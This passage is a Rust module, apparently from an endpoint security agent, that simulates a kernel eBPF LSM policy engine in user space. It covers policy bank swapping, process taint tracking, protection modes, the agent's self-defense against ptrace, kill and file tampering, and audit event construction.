//! 与内核 `planes/host/bpf/lsm/xdr_lsm.bpf.c` 逐字节语义对齐的用户态有状态策略仿真器与审计事件转换器。
//!
//! 用途：
//! 1. 将内核 `LSM_EVENTS` `RingBuf` 产出的 `LsmAuditEvent` 归一化封装为 `Priority::Critical` 的 `AgentEvent`，
//!    在顶层 `attributes` 注入 `rule_id`、`ioa_id`、`lsm_hook`、`enforcement_action` 与 `protection_mode`；
//! 2. 在任意平台（Linux / macOS / Windows CI）对编译后的定长 `KernelClause` 双槽表、`PROC_STATE` 染色继承、
//!    三档防护模式门控以及探针内核级自保护进行确定性回归仿真与干跑预检（Dry-Run）。

use std::collections::{BTreeMap, HashMap, HashSet};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::time::{SystemTime, UNIX_EPOCH};

use xdr_proto::pb::{AgentEvent, EventPriority};

use super::abi::{
    self, ARGS_PATTERN_LEN, ARGS_WINDOW_LEN, HookSpan, KernelClause, KernelConfig, LsmAuditEvent,
    MAX_CLAUSES_PER_BANK, MAX_HOOK_SLOTS, MAX_SCAN_PER_HOOK, NetSetLpmKey, PATH_PATTERN_LEN,
    POSTFIX_MAX_LEN, PathSetKey, ProcStateEntry, ProtectedInode, RULE_ID_LEN,
};
use super::compiler::CompiledPolicy;
use super::model::ProtectionMode;

/// 单次钩子调用的上下文输入（对应内核 `eval_scratch` + 目标进程/Inode 参数）。
#[derive(Debug, Clone)]
pub struct SimCall {
    pub hook_id: u16,
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub comm: String,
    pub binary_path: String,
    pub target_path: String,
    /// `ProcessExec` 钩子命令行参数字符串（内核与仿真器均截取前 `ARGS_WINDOW_LEN = 256` 字节窗口）
    pub args: String,
    pub access_ops: u32,
    pub in_container: bool,
    pub parent_in_container: bool,
    pub is_suid: bool,
    pub remote_ip: Option<IpAddr>,
    pub remote_port: u16,
    pub remote_proto: u8,
    pub target_pid: Option<u32>,
    pub signal: i32,
    pub target_inode: Option<ProtectedInode>,
    /// `FileRename` 源路径（`old_dentry->d_inode`），用于 1:1 镜像 `agent_tgid` 原子替换接力保护
    pub source_inode: Option<ProtectedInode>,
    /// 目标文件当前硬链接计数（缺省 `None` 视为 `1`；自升级硬链接 `.prev` 时为 `2`）
    pub target_nlink: Option<u32>,
    /// 目标 inode 是否为目录（目录永不被 `unlink`/`rename` 文件逻辑摘除）
    pub target_is_dir: bool,
}

impl Default for SimCall {
    fn default() -> Self {
        Self {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 1000,
            ppid: 1,
            uid: 0,
            comm: String::new(),
            binary_path: String::new(),
            target_path: String::new(),
            args: String::new(),
            access_ops: 0,
            in_container: false,
            parent_in_container: false,
            is_suid: false,
            remote_ip: None,
            remote_port: 0,
            remote_proto: 0,
            target_pid: None,
            signal: 0,
            target_inode: None,
            source_inode: None,
            target_nlink: None,
            target_is_dir: false,
        }
    }
}

/// 单次 LSM 钩子评估结论。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EvalOutcome {
    /// 返回给内核调用链的错误码（`0` 放行，负值如 `-1` / `-13` 同步拒绝）
    pub ret_errno: i32,
    /// 是否在内核态向当前违规进程投递了 `SIGKILL`
    pub sigkilled: bool,
    /// 产出的审计/阻断事件（若有）
    pub audit_event: Option<LsmAuditEvent>,
}

/// 双槽（Bank A / Bank B）+ `TASK_STATE` + `NET_SETS` / `PATH_SETS` + `PROTECTED_INODES` 内核状态机仿真器。
pub struct PolicySimulator {
    pub cfg: KernelConfig,
    spans_a: [HookSpan; MAX_HOOK_SLOTS],
    spans_b: [HookSpan; MAX_HOOK_SLOTS],
    clauses_a: Vec<KernelClause>,
    clauses_b: Vec<KernelClause>,
    net_sets_a: HashMap<(u16, u8), Vec<NetSetLpmKey>>,
    net_sets_b: HashMap<(u16, u8), Vec<NetSetLpmKey>>,
    path_sets_a: HashSet<PathSetKey>,
    path_sets_b: HashSet<PathSetKey>,
    proc_state: HashMap<u32, ProcStateEntry>,
    protected_inodes: HashSet<ProtectedInode>,
    rule_ioas: BTreeMap<String, String>,
}

impl PolicySimulator {
    pub fn new(agent_tgid: u32) -> Self {
        Self {
            cfg: KernelConfig {
                active_bank: 0,
                protection_mode: abi::MODE_DISABLED,
                policy_version: 0,
                agent_tgid,
                self_defense_flags: 0,
                init_mnt_ns: 1,
            },
            spans_a: [HookSpan::default(); MAX_HOOK_SLOTS],
            spans_b: [HookSpan::default(); MAX_HOOK_SLOTS],
            clauses_a: vec![KernelClause::default(); MAX_CLAUSES_PER_BANK],
            clauses_b: vec![KernelClause::default(); MAX_CLAUSES_PER_BANK],
            net_sets_a: HashMap::new(),
            net_sets_b: HashMap::new(),
            path_sets_a: HashSet::new(),
            path_sets_b: HashSet::new(),
            proc_state: HashMap::new(),
            protected_inodes: HashSet::new(),
            rule_ioas: BTreeMap::new(),
        }
    }

    pub fn protect_inode(&mut self, inode: ProtectedInode) {
        self.protected_inodes.insert(inode);
    }

    pub fn is_inode_protected(&self, inode: ProtectedInode) -> bool {
        self.protected_inodes.contains(&inode)
    }

    /// 模拟内核双槽（Inactive Bank -> Active Bank）零空窗原子策略切换（含双槽 CIDR/路径集合同步翻转）。
    pub fn swap_policy(&mut self, compiled: &CompiledPolicy) {
        let next_bank = if self.cfg.active_bank == 0 { 1 } else { 0 };
        let (dst_spans, dst_clauses, dst_net_sets, dst_path_sets) = if next_bank == 1 {
            (
                &mut self.spans_b,
                &mut self.clauses_b,
                &mut self.net_sets_b,
                &mut self.path_sets_b,
            )
        } else {
            (
                &mut self.spans_a,
                &mut self.clauses_a,
                &mut self.net_sets_a,
                &mut self.path_sets_a,
            )
        };

        *dst_spans = compiled.spans;
        for slot in dst_clauses.iter_mut() {
            *slot = KernelClause::default();
        }
        for (idx, clause) in compiled.clauses.iter().enumerate() {
            dst_clauses[idx] = *clause;
        }

        dst_net_sets.clear();
        for &key in &compiled.net_sets {
            dst_net_sets
                .entry((key.set_id(), key.family()))
                .or_default()
                .push(key);
        }
        dst_path_sets.clear();
        for &key in &compiled.path_sets {
            dst_path_sets.insert(key);
        }

        // 单次配置字翻转切换活跃槽位，保留既有 TASK_STATE 染色上下文
        self.cfg.active_bank = next_bank;
        self.cfg.protection_mode = compiled.mode.to_abi();
        self.cfg.policy_version = compiled.version;
        self.cfg.self_defense_flags = compiled.self_defense.to_flags();
        self.rule_ioas = compiled.rule_ioas.clone();
    }

    pub fn rule_ioas(&self) -> &BTreeMap<String, String> {
        &self.rule_ioas
    }

    /// 按与 `xdr_lsm.bpf.c` 完全一致的顺序执行自保护判定、状态继承、策略子句扫描与放行后身份提交。
    pub fn evaluate(&mut self, call: &SimCall) -> EvalOutcome {
        // 0. 镜像内核 lsm_inode_{unlink,rename}：全模式（含 MODE_DISABLED）下对 agent_tgid
        // 执行零窗口 PROTECTED_INODES 接力与旧键清理，并立即放行。
        if self.cfg.agent_tgid != 0
            && call.pid == self.cfg.agent_tgid
            && matches!(call.hook_id, abi::HOOK_FILE_UNLINK | abi::HOOK_FILE_RENAME)
        {
            let can_delete = !call.target_is_dir && call.target_nlink.unwrap_or(1) <= 1;
            if let Some(target_ino) = call.target_inode {
                match call.hook_id {
                    abi::HOOK_FILE_UNLINK if can_delete => {
                        self.protected_inodes.remove(&target_ino);
                    }
                    abi::HOOK_FILE_RENAME
                        if call.source_inode != Some(target_ino)
                            && self.protected_inodes.contains(&target_ino) =>
                    {
                        if let Some(src_ino) = call.source_inode {
                            self.protected_inodes.insert(src_ino);
                        }
                        if can_delete {
                            self.protected_inodes.remove(&target_ino);
                        }
                    }
                    _ => {}
                }
            }
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        if self.cfg.protection_mode == abi::MODE_DISABLED {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        // 1. task_kill 专用自保护钩子
        if call.hook_id == abi::HOOK_SELF_DEFENSE && call.signal != 0 {
            return self.eval_task_kill(call);
        }

        // 2. 初始化进程状态（继承已登记自身状态或未 exec 父进程染色状态）
        // F3 修复：ProcessExec 候选二进制身份仅在策略评估放行（ret_errno == 0）后提交至 proc_state。
        let (mut cur_state, mut has_state, mut cur_follow, mut cur_bin, parent_bin) =
            self.resolve_lineage(call);

        if call.hook_id == abi::HOOK_PROCESS_EXEC {
            if !call.binary_path.is_empty() {
                cur_bin = call.binary_path.clone();
            }
        } else if !call.binary_path.is_empty() && cur_bin.is_empty() {
            cur_bin = call.binary_path.clone();
        }

        // 3. ptrace 自保护检查
        if call.hook_id == abi::HOOK_PTRACE
            && self.cfg.protection_mode == abi::MODE_ENFORCING
            && (self.cfg.self_defense_flags & abi::SD_PROTECT_PROCESS) != 0
            && self.cfg.agent_tgid != 0
            && call.target_pid == Some(self.cfg.agent_tgid)
            && call.pid != self.cfg.agent_tgid
        {
            let ev = self.make_audit_event(
                call,
                &cur_bin,
                abi::HOOK_SELF_DEFENSE,
                abi::ACT_OVERRIDE,
                abi::DEFAULT_ERRNO_EPERM,
                "__self_defense_ptrace__",
            );
            return EvalOutcome {
                ret_errno: abi::DEFAULT_ERRNO_EPERM,
                sigkilled: false,
                audit_event: Some(ev),
            };
        }

        // 4. 受保护文件 Inode 自保护检查（写 / 删除 / 重命名；rename 同步校验 source_inode 与 target_inode）
        let mutates_file = match call.hook_id {
            abi::HOOK_FILE_OPEN => (call.access_ops & (abi::ACC_WRITE | abi::ACC_APPEND)) != 0,
            abi::HOOK_FILE_UNLINK | abi::HOOK_FILE_RENAME => true,
            _ => false,
        };
        let protected_hit = call
            .target_inode
            .is_some_and(|ino| self.protected_inodes.contains(&ino))
            || (call.hook_id == abi::HOOK_FILE_RENAME
                && call
                    .source_inode
                    .is_some_and(|ino| self.protected_inodes.contains(&ino)));
        if mutates_file
            && self.cfg.protection_mode == abi::MODE_ENFORCING
            && (self.cfg.self_defense_flags & abi::SD_PROTECT_FILES) != 0
            && (self.cfg.agent_tgid == 0 || call.pid != self.cfg.agent_tgid)
            && protected_hit
        {
            let ev = self.make_audit_event(
                call,
                &cur_bin,
                abi::HOOK_SELF_DEFENSE,
                abi::ACT_OVERRIDE,
                abi::DEFAULT_ERRNO_EPERM,
                "__self_defense_inode__",
            );
            return EvalOutcome {
                ret_errno: abi::DEFAULT_ERRNO_EPERM,
                sigkilled: false,
                audit_event: Some(ev),
            };
        }

        // 5. Agent 自身进程豁免全部业务阻断规则，防止控制流与取证自锁
        if self.cfg.agent_tgid != 0 && call.pid == self.cfg.agent_tgid {
            if call.hook_id == abi::HOOK_PROCESS_EXEC {
                self.commit_exec_identity(call, &cur_bin, cur_state, has_state, cur_follow);
            }
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        let slot = call.hook_id as usize;
        if slot >= MAX_HOOK_SLOTS {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }
        let (spans, clauses, net_sets, path_sets) = if self.cfg.active_bank == 1 {
            (
                &self.spans_b,
                &self.clauses_b,
                &self.net_sets_b,
                &self.path_sets_b,
            )
        } else {
            (
                &self.spans_a,
                &self.clauses_a,
                &self.net_sets_a,
                &self.path_sets_a,
            )
        };
        let span = spans[slot];
        if span.count == 0 {
            if call.hook_id == abi::HOOK_PROCESS_EXEC {
                self.commit_exec_identity(call, &cur_bin, cur_state, has_state, cur_follow);
            }
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        let mut bin_buf = [0u8; PATH_PATTERN_LEN];
        let bin_len = write_c_buf(&mut bin_buf, &cur_bin) as u32;
        let mut parent_buf = [0u8; PATH_PATTERN_LEN];
        let parent_len = write_c_buf(&mut parent_buf, &parent_bin) as u32;
        let target_str = if call.hook_id == abi::HOOK_PROCESS_EXEC && call.target_path.is_empty() {
            &cur_bin
        } else {
            &call.target_path
        };
        let mut target_buf = [0u8; PATH_PATTERN_LEN];
        let target_len = write_c_buf(&mut target_buf, target_str) as u32;
        let mut args_buf = [0u8; ARGS_WINDOW_LEN];
        let args_len = write_args_window(&mut args_buf, &call.args) as u32;
        // 双栈 IPv4-mapped IPv6（::ffff:a.b.c.d）先解包归一化为标准 IPv4，再匹配 CIDR 与 LPM_TRIE 集合
        let (remote_family, remote_addr) = encode_ip(call.remote_ip.map(canonicalize_ip));

        let count = (span.count as usize).min(MAX_SCAN_PER_HOOK);
        let base = span.start as usize;

        for i in 0..count {
            let idx = (base + i) & (MAX_CLAUSES_PER_BANK - 1);
            let c = &clauses[idx];
            if c.hook_id != call.hook_id {
                continue;
            }
            if !clause_matches_host(
                c,
                call,
                has_state != 0,
                cur_state,
                (&bin_buf, bin_len),
                (&parent_buf, parent_len),
                (&target_buf, target_len),
                (&args_buf, args_len),
                remote_family,
                &remote_addr,
                net_sets,
                path_sets,
            ) {
                continue;
            }

            let rule_id = abi::c_bytes_to_str(&c.rule_id);
            let act = c.action_flags;
            let deny_err = if c.override_errno < 0 {
                c.override_errno
            } else {
                abi::DEFAULT_ERRNO_EPERM
            };
            let wants_block = (act & (abi::ACT_OVERRIDE | abi::ACT_SIGKILL)) != 0;
            let state_mutated = (act
                & (abi::ACT_STATE_SET | abi::ACT_STATE_DELETE | abi::ACT_FOLLOW_CHILDREN))
                != 0;
            if state_mutated {
                if (act & abi::ACT_STATE_SET) != 0 {
                    cur_state = c.next_state;
                    has_state = 1;
                } else if (act & abi::ACT_STATE_DELETE) != 0 {
                    cur_state = 0;
                    has_state = 0;
                }
                if (act & abi::ACT_FOLLOW_CHILDREN) != 0 {
                    cur_follow = 1;
                }
            }

            let will_block = wants_block && self.cfg.protection_mode != abi::MODE_OBSERVE_ONLY;

            if call.hook_id == abi::HOOK_PROCESS_EXEC {
                if !will_block {
                    // 仅当 execve 放行后，提交新二进制身份、参数与状态
                    self.commit_exec_identity(call, &cur_bin, cur_state, has_state, cur_follow);
                } else if state_mutated && let Some(existing) = self.proc_state.get_mut(&call.pid) {
                    // execve 被拒绝时保留原二进制身份不变，仅同步状态变更
                    existing.state_val = cur_state;
                    existing.has_state = has_state;
                    existing.follow_children = cur_follow;
                }
            } else if state_mutated {
                let mut next_entry =
                    self.proc_state
                        .get(&call.pid)
                        .copied()
                        .unwrap_or_else(|| ProcStateEntry {
                            ppid: call.ppid,
                            base_uid: call.uid,
                            binary_len: bin_len,
                            binary_path: bin_buf,
                            ..Default::default()
                        });
                next_entry.state_val = cur_state;
                next_entry.has_state = has_state;
                next_entry.follow_children = cur_follow;
                next_entry.binary_len = bin_len;
                next_entry.ppid = call.ppid;
                next_entry.binary_path = bin_buf;
                next_entry.binary_path[PATH_PATTERN_LEN - 1] = 0;
                self.proc_state.insert(call.pid, next_entry);
            }

            if !wants_block {
                let audit_event = if (act & abi::ACT_POST) != 0 {
                    Some(self.make_audit_event(
                        call,
                        &cur_bin,
                        call.hook_id,
                        abi::ACT_POST,
                        0,
                        &rule_id,
                    ))
                } else {
                    None
                };
                return EvalOutcome {
                    ret_errno: 0,
                    sigkilled: false,
                    audit_event,
                };
            }

            if self.cfg.protection_mode == abi::MODE_OBSERVE_ONLY {
                let ev = self.make_audit_event(
                    call,
                    &cur_bin,
                    call.hook_id,
                    act | abi::ACT_WOULD_BLOCK,
                    deny_err,
                    &rule_id,
                );
                return EvalOutcome {
                    ret_errno: 0,
                    sigkilled: false,
                    audit_event: Some(ev),
                };
            }

            if self.cfg.protection_mode == abi::MODE_COMPATIBLE {
                let ev = self.make_audit_event(
                    call,
                    &cur_bin,
                    call.hook_id,
                    abi::ACT_OVERRIDE,
                    deny_err,
                    &rule_id,
                );
                return EvalOutcome {
                    ret_errno: deny_err,
                    sigkilled: false,
                    audit_event: Some(ev),
                };
            }

            let sigkilled = (act & abi::ACT_SIGKILL) != 0;
            let action_taken = if sigkilled {
                abi::ACT_OVERRIDE | abi::ACT_SIGKILL
            } else {
                abi::ACT_OVERRIDE
            };
            let ev = self.make_audit_event(
                call,
                &cur_bin,
                call.hook_id,
                action_taken,
                deny_err,
                &rule_id,
            );
            return EvalOutcome {
                ret_errno: deny_err,
                sigkilled,
                audit_event: Some(ev),
            };
        }

        if call.hook_id == abi::HOOK_PROCESS_EXEC {
            self.commit_exec_identity(call, &cur_bin, cur_state, has_state, cur_follow);
        }

        EvalOutcome {
            ret_errno: 0,
            sigkilled: false,
            audit_event: None,
        }
    }

    /// 模拟 `lsm.s/bprm_committed_creds` 阶段二 `strictZeroToctou` 复核（1:1 对齐 `xdr_lsm.bpf.c`）：
    /// - 仅扫描带 `ACT_STRICT_ZERO_TOCTOU` 标志的 `HOOK_PROCESS_EXEC` 子句；
    /// - `bprm_committed_creds` 为 `void` 钩子，`ret_errno` 恒为 `0`；
    /// - 仅在 `MODE_ENFORCING` 且规则动作含 `ACT_OVERRIDE | ACT_SIGKILL` 时发送 `SIGKILL`，
    ///   对 `Post`、`MODE_OBSERVE_ONLY` 与 `MODE_COMPATIBLE` 仅上报审计/`would_block` 事件而不杀进程。
    pub fn evaluate_committed_creds(&mut self, call: &SimCall) -> EvalOutcome {
        if self.cfg.protection_mode == abi::MODE_DISABLED {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }
        if self.cfg.agent_tgid != 0 && call.pid == self.cfg.agent_tgid {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        let (mut cur_state, mut has_state, mut cur_follow, mut cur_bin, parent_bin) =
            self.resolve_lineage(call);
        if !call.binary_path.is_empty() {
            cur_bin = call.binary_path.clone();
        }

        let (spans, clauses, net_sets, path_sets) = if self.cfg.active_bank == 1 {
            (
                &self.spans_b,
                &self.clauses_b,
                &self.net_sets_b,
                &self.path_sets_b,
            )
        } else {
            (
                &self.spans_a,
                &self.clauses_a,
                &self.net_sets_a,
                &self.path_sets_a,
            )
        };
        let span = spans[abi::HOOK_PROCESS_EXEC as usize];
        if span.count == 0 {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }

        let mut stage2_call = call.clone();
        stage2_call.hook_id = abi::HOOK_PROCESS_EXEC;
        stage2_call.access_ops = abi::ACC_EXEC;

        let mut bin_buf = [0u8; PATH_PATTERN_LEN];
        let bin_len = write_c_buf(&mut bin_buf, &cur_bin) as u32;
        let mut parent_buf = [0u8; PATH_PATTERN_LEN];
        let parent_len = write_c_buf(&mut parent_buf, &parent_bin) as u32;
        let mut target_buf = [0u8; PATH_PATTERN_LEN];
        let target_len = write_c_buf(&mut target_buf, &cur_bin) as u32;
        let mut args_buf = [0u8; ARGS_WINDOW_LEN];
        let args_len = write_args_window(&mut args_buf, &stage2_call.args) as u32;
        let (remote_family, remote_addr) = encode_ip(None);

        let count = (span.count as usize).min(MAX_SCAN_PER_HOOK);
        let base = span.start as usize;

        for i in 0..count {
            let idx = (base + i) & (MAX_CLAUSES_PER_BANK - 1);
            let c = &clauses[idx];
            if c.hook_id != abi::HOOK_PROCESS_EXEC {
                continue;
            }
            if (c.action_flags & abi::ACT_STRICT_ZERO_TOCTOU) == 0 || c.args_op == abi::STR_OP_NONE
            {
                continue;
            }
            if !clause_matches_host(
                c,
                &stage2_call,
                has_state != 0,
                cur_state,
                (&bin_buf, bin_len),
                (&parent_buf, parent_len),
                (&target_buf, target_len),
                (&args_buf, args_len),
                remote_family,
                &remote_addr,
                net_sets,
                path_sets,
            ) {
                continue;
            }

            let rule_id = abi::c_bytes_to_str(&c.rule_id);
            let act = c.action_flags;
            let next_state = c.next_state;
            let deny_err = if c.override_errno < 0 {
                c.override_errno
            } else {
                abi::DEFAULT_ERRNO_EPERM
            };
            let wants_block = (act & (abi::ACT_OVERRIDE | abi::ACT_SIGKILL)) != 0;
            let state_mutated = (act
                & (abi::ACT_STATE_SET | abi::ACT_STATE_DELETE | abi::ACT_FOLLOW_CHILDREN))
                != 0;
            let will_sigkill = wants_block && self.cfg.protection_mode == abi::MODE_ENFORCING;

            if state_mutated && !will_sigkill {
                if (act & abi::ACT_STATE_SET) != 0 {
                    cur_state = next_state;
                    has_state = 1;
                } else if (act & abi::ACT_STATE_DELETE) != 0 {
                    cur_state = 0;
                    has_state = 0;
                }
                if (act & abi::ACT_FOLLOW_CHILDREN) != 0 {
                    cur_follow = 1;
                }
                let mut next_entry = self
                    .proc_state
                    .get(&stage2_call.pid)
                    .copied()
                    .unwrap_or_else(|| ProcStateEntry {
                        ppid: stage2_call.ppid,
                        base_uid: stage2_call.uid,
                        binary_len: bin_len,
                        binary_path: bin_buf,
                        args_len,
                        args: args_buf,
                        ..Default::default()
                    });
                next_entry.state_val = cur_state;
                next_entry.has_state = has_state;
                next_entry.follow_children = cur_follow;
                next_entry.ppid = stage2_call.ppid;
                next_entry.binary_len = bin_len;
                next_entry.binary_path = bin_buf;
                next_entry.binary_path[PATH_PATTERN_LEN - 1] = 0;
                if args_len > 0 {
                    next_entry.args_len = args_len;
                    next_entry.args = args_buf;
                }
                self.proc_state.insert(stage2_call.pid, next_entry);
            }

            if !wants_block {
                let audit_event = if (act & abi::ACT_POST) != 0 {
                    Some(self.make_audit_event(
                        &stage2_call,
                        &cur_bin,
                        abi::HOOK_PROCESS_EXEC,
                        abi::ACT_POST | abi::ACT_STRICT_ZERO_TOCTOU,
                        0,
                        &rule_id,
                    ))
                } else {
                    None
                };
                return EvalOutcome {
                    ret_errno: 0,
                    sigkilled: false,
                    audit_event,
                };
            }

            if self.cfg.protection_mode == abi::MODE_ENFORCING {
                let ev = self.make_audit_event(
                    &stage2_call,
                    &cur_bin,
                    abi::HOOK_PROCESS_EXEC,
                    abi::ACT_OVERRIDE | abi::ACT_SIGKILL | abi::ACT_STRICT_ZERO_TOCTOU,
                    deny_err,
                    &rule_id,
                );
                return EvalOutcome {
                    ret_errno: 0,
                    sigkilled: true,
                    audit_event: Some(ev),
                };
            }

            let ev = self.make_audit_event(
                &stage2_call,
                &cur_bin,
                abi::HOOK_PROCESS_EXEC,
                act | abi::ACT_WOULD_BLOCK,
                deny_err,
                &rule_id,
            );
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: Some(ev),
            };
        }

        EvalOutcome {
            ret_errno: 0,
            sigkilled: false,
            audit_event: None,
        }
    }

    fn commit_exec_identity(
        &mut self,
        call: &SimCall,
        cur_bin: &str,
        cur_state: u64,
        has_state: u32,
        cur_follow: u32,
    ) {
        let mut entry = ProcStateEntry {
            ppid: call.ppid,
            base_uid: call.uid,
            ..Default::default()
        };
        if has_state != 0 {
            entry.state_val = cur_state;
            entry.has_state = has_state;
        }
        if cur_follow != 0 {
            entry.follow_children = 1;
        }
        entry.binary_len = write_c_buf(&mut entry.binary_path, cur_bin) as u32;
        entry.args_len = write_args_window(&mut entry.args, &call.args) as u32;
        self.proc_state.insert(call.pid, entry);
    }

    fn eval_task_kill(&self, call: &SimCall) -> EvalOutcome {
        if self.cfg.protection_mode != abi::MODE_ENFORCING
            || (self.cfg.self_defense_flags & abi::SD_PROTECT_PROCESS) == 0
            || self.cfg.agent_tgid == 0
            || call.target_pid != Some(self.cfg.agent_tgid)
            || call.signal == 0
            || call.pid <= 1
            || call.pid == self.cfg.agent_tgid
        {
            return EvalOutcome {
                ret_errno: 0,
                sigkilled: false,
                audit_event: None,
            };
        }
        let ev = self.make_audit_event(
            call,
            &call.binary_path,
            abi::HOOK_SELF_DEFENSE,
            abi::ACT_OVERRIDE,
            abi::DEFAULT_ERRNO_EPERM,
            "__self_defense_kill__",
        );
        EvalOutcome {
            ret_errno: abi::DEFAULT_ERRNO_EPERM,
            sigkilled: false,
            audit_event: Some(ev),
        }
    }

    fn resolve_lineage(&self, call: &SimCall) -> (u64, u32, u32, String, String) {
        let parent_bin = if call.ppid != 0 {
            self.proc_state
                .get(&call.ppid)
                .map(|p| abi::c_bytes_to_str(&p.binary_path))
                .unwrap_or_default()
        } else {
            String::new()
        };

        if let Some(self_st) = self.proc_state.get(&call.pid) {
            return (
                self_st.state_val,
                self_st.has_state,
                self_st.follow_children,
                abi::c_bytes_to_str(&self_st.binary_path),
                parent_bin,
            );
        }
        if call.ppid != 0
            && let Some(pst) = self.proc_state.get(&call.ppid)
        {
            // 与内核 `lsm_task_alloc` 保持 1:1 语义一致：仅当父进程置位 `follow_children != 0` 时
            // 才向派生子进程继承染色状态，否则子进程状态清零。
            let (state_val, has_state, follow_children) = if pst.follow_children != 0 {
                (pst.state_val, pst.has_state, pst.follow_children)
            } else {
                (0, 0, 0)
            };
            return (
                state_val,
                has_state,
                follow_children,
                abi::c_bytes_to_str(&pst.binary_path),
                parent_bin,
            );
        }
        (0, 0, 0, call.binary_path.clone(), parent_bin)
    }

    fn make_audit_event(
        &self,
        call: &SimCall,
        binary_path: &str,
        hook_id: u16,
        action_taken: u16,
        errno_ret: i32,
        rule_id: &str,
    ) -> LsmAuditEvent {
        let (remote_family, remote_addr) = encode_ip(call.remote_ip.map(canonicalize_ip));
        let mut comm = [0u8; abi::COMM_LEN];
        write_c_buf(&mut comm, &call.comm);
        let mut rid = [0u8; RULE_ID_LEN];
        write_c_buf(&mut rid, rule_id);
        let mut bin = [0u8; PATH_PATTERN_LEN];
        write_c_buf(&mut bin, binary_path);
        let mut target = [0u8; PATH_PATTERN_LEN];
        let t_str = if hook_id == abi::HOOK_PROCESS_EXEC && call.target_path.is_empty() {
            binary_path
        } else {
            &call.target_path
        };
        write_c_buf(&mut target, t_str);

        LsmAuditEvent {
            ts_ns: SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos() as u64,
            policy_version: self.cfg.policy_version,
            pid: call.pid,
            ppid: call.ppid,
            uid: call.uid,
            hook_id,
            action_taken,
            errno_ret,
            access_ops: call.access_ops,
            remote_port: call.remote_port,
            remote_family,
            in_container: u8::from(call.in_container),
            remote_addr,
            comm,
            rule_id: rid,
            binary_path: bin,
            target_path: target,
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn clause_matches_host(
    c: &KernelClause,
    call: &SimCall,
    has_state: bool,
    cur_state: u64,
    (bin_buf, bin_len): (&[u8; PATH_PATTERN_LEN], u32),
    (parent_buf, parent_len): (&[u8; PATH_PATTERN_LEN], u32),
    (target_buf, target_len): (&[u8; PATH_PATTERN_LEN], u32),
    (args_buf, args_len): (&[u8; ARGS_WINDOW_LEN], u32),
    remote_family: u8,
    remote_addr: &[u8; 16],
    net_sets: &HashMap<(u16, u8), Vec<NetSetLpmKey>>,
    path_sets: &HashSet<PathSetKey>,
) -> bool {
    if c.access_mask != 0 && (call.access_ops & c.access_mask) == 0 {
        return false;
    }
    if c.container_filter == abi::FILTER_REQUIRE_TRUE && !call.in_container {
        return false;
    }
    if c.container_filter == abi::FILTER_REQUIRE_FALSE && call.in_container {
        return false;
    }
    if c.parent_container_filter == abi::FILTER_REQUIRE_TRUE && !call.parent_in_container {
        return false;
    }
    if c.parent_container_filter == abi::FILTER_REQUIRE_FALSE && call.parent_in_container {
        return false;
    }
    if c.suid_filter == abi::FILTER_REQUIRE_TRUE && !call.is_suid {
        return false;
    }
    if c.suid_filter == abi::FILTER_REQUIRE_FALSE && call.is_suid {
        return false;
    }
    if c.uid_op == abi::UID_OP_IN_RANGE {
        if call.uid < c.uid_min || call.uid > c.uid_max {
            return false;
        }
    } else if c.uid_op == abi::UID_OP_NOT_IN_RANGE && call.uid >= c.uid_min && call.uid <= c.uid_max
    {
        return false;
    }

    if c.state_op == abi::STATE_OP_EQUAL {
        if !has_state || cur_state != c.expected_state {
            return false;
        }
    } else if c.state_op == abi::STATE_OP_NOT_EQUAL && has_state && cur_state == c.expected_state {
        return false;
    }

    if !match_string_host(c.bin_op, &c.bin_pat, c.bin_len, bin_buf, bin_len) {
        return false;
    }
    if !match_string_host(
        c.parent_bin_op,
        &c.parent_bin_pat,
        c.parent_bin_len,
        parent_buf,
        parent_len,
    ) {
        return false;
    }
    if !match_string_host(c.path_op, &c.path_pat, c.path_len, target_buf, target_len) {
        return false;
    }
    if !match_args_host(c.args_op, &c.args_pat, c.args_len, args_buf, args_len) {
        return false;
    }

    if c.path_set_op != abi::SET_OP_NONE {
        let lookup = PathSetKey {
            set_id: u32::from(c.path_set_id),
            _pad: 0,
            path: *target_buf,
        };
        let in_set = path_sets.contains(&lookup);
        if c.path_set_op == abi::SET_OP_IN && !in_set {
            return false;
        }
        if c.path_set_op == abi::SET_OP_NOT_IN && in_set {
            return false;
        }
    }

    if c.net_proto != 0 && call.remote_proto != c.net_proto {
        return false;
    }
    if c.port_max != 0 && (call.remote_port < c.port_min || call.remote_port > c.port_max) {
        return false;
    }
    if c.net_cidr_op == abi::CIDR_OP_IN {
        if c.net_family != 0 && remote_family != c.net_family {
            return false;
        }
        if !match_cidr_128_host(remote_addr, &c.net_addr, &c.net_mask) {
            return false;
        }
    } else if c.net_cidr_op == abi::CIDR_OP_NOT_IN {
        // 异族地址（例如 IPv6 连接命中 IPv4 白名单 negateCidrs=["10.0.0.0/8"]）视为不在白名单网段内，
        // 防止 IPv6 C2 绕过 IPv4 出站白名单；仅当无有效目标地址（remote_family == 0）时不匹配。
        if remote_family == 0 {
            return false;
        }
        if (c.net_family == 0 || remote_family == c.net_family)
            && match_cidr_128_host(remote_addr, &c.net_addr, &c.net_mask)
        {
            return false;
        }
    } else if c.net_family != 0 && remote_family != c.net_family {
        return false;
    }

    if c.net_set_op != abi::SET_OP_NONE {
        if remote_family == 0 {
            return false;
        }
        let in_set = net_sets
            .get(&(c.net_set_id, remote_family))
            .is_some_and(|keys| {
                keys.iter()
                    .any(|k| k.matches_ip(c.net_set_id, remote_family, remote_addr))
            });
        if c.net_set_op == abi::SET_OP_IN && !in_set {
